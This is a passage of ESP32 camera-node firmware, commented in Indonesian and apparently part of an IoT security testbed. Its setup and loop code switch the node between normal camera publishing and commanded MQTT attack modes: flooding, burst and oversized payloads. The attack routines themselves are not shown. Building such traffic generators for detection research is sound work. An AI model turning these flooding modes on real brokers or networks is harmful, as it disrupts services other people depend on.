  setLED(false); delay(60); setLED(true);      // kedip singkat = kirim
}

void setup() {
  Serial.begin(115200);
  pinMode(PIN_LED, OUTPUT);
  setLED(false);

  // v9.2.6: banner versi — verifikasi firmware baru sudah terpasang
  Serial.println();
  Serial.println("=== MINT Node 3 KAMERA — firmware v9.3.3-ATK "
                 "(serangan + hotfix brownout v9.2.6) ===");
  Serial.printf("[PWR] PSRAM: %s\n", psramFound()
                ? "ada (buffer ganda kamera + S3 32 KB)"
                : "TIDAK ada (fb_count=1, S3 dibatasi 8 KB — "
                  "cek Tools > PSRAM: enabled)");
  Serial.println("[PWR] suplai wajib 5V >= 2A + kapasitor 470-1000 uF");

  camOk = initKamera();                 // gagal kamera TIDAK fatal (v9.1)
  Serial.println(camOk ? "[CAM] kamera siap (VGA, grab-latest)"
                       : "[CAM] init gagal — node tetap online, "
                         "akan coba re-init otomatis");

  delay(800);                           // v9.2.6: jeda — suplai stabil
                                        // sebelum radio WiFi menarik arus
  sambungkanWiFi();

  mqtt.setBufferSize(ATK_BUF);          // muat JPEG + payload S3 (47 KB)
  mqtt.setServer(MQTT_HOST, MQTT_PORT);
  mqtt.setKeepAlive(30);
  mqtt.setSocketTimeout(4);             // v9.2.6: 4 dtk
  mqtt.setCallback(saatPerintahMasuk);  // topik perintah aktif
  randomSeed(esp_random());             // benih acak utk S2/S3

  Serial.println();
  Serial.println("[v9.3.3-ATK] Firmware node 3 siap. Perintah serangan:");
  Serial.println("           S1 [dtk] [rate] | S1N [jumlah] [rate] | S2 [dtk] [burst] | S3 [dtk] [KB] |");
  Serial.println("           S4 [dtk] [rate] | NORMAL | STATUS");
  Serial.println("           (Serial Monitor ini — kabel FTDI terpasang —");
  Serial.println("            atau topik iot/cmd/kamera & iot/cmd/all)");
  Serial.println();
}

void loop() {
  rawatKoneksi();
  bacaSerial();

  if (!mqtt.connected()) { delay(100); return; }

  switch (mode) {
    case MD_BANJIR:   loopBanjir();   break;
    case MD_BURST:    loopBurst();    break;
    case MD_OVERSIZE: loopOversize(); break;
    default:          loopNormal();   break;
  }

  laporanMaju();       // progres serangan tiap 5 dtk (v9.3.2)
}
